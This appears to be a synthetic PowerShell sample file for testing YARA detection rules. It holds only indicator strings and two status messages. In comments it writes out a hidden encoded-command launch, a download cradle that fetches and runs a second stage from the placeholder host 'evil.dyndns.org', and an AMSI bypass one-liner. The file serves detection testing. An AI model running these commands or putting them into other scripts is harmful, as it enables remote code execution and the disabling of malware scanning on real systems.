# SYNTHETIC POWERSHELL DROPPER — FOR YARA RULE TESTING ONLY
# This script is NOT functional. It contains indicator strings for YARA testing.
# Created by YARAForge sample generator.

# Pattern: Encoded command execution
# powershell.exe -ExecutionPolicy Bypass -WindowStyle Hidden -EncodedCommand SQBFAFgA

# Pattern: Download cradle
# $client = New-Object Net.WebClient
# $client.DownloadString('https://evil.dyndns.org/stage2')|IEX

# Pattern: AMSI bypass reference
# [Ref].Assembly.GetType('System.Management.Automation.AmsiUtils').GetField('amsiInitFailed','NonPublic,Static').SetValue($null,$true)

# Test indicators (not executed)
$indicators = @(
    "-ExecutionPolicy Bypass",
    "-WindowStyle Hidden",
    "-EncodedCommand",
    "Net.WebClient",
    "DownloadString(",
    "IEX(",
    "amsiInitFailed",
    "AmsiScanBuffer",
    "Invoke-Expression"
)

Write-Host "YARAForge test file: PowerShell dropper indicators present"
Write-Host "File contains $($indicators.Count) test indicators"
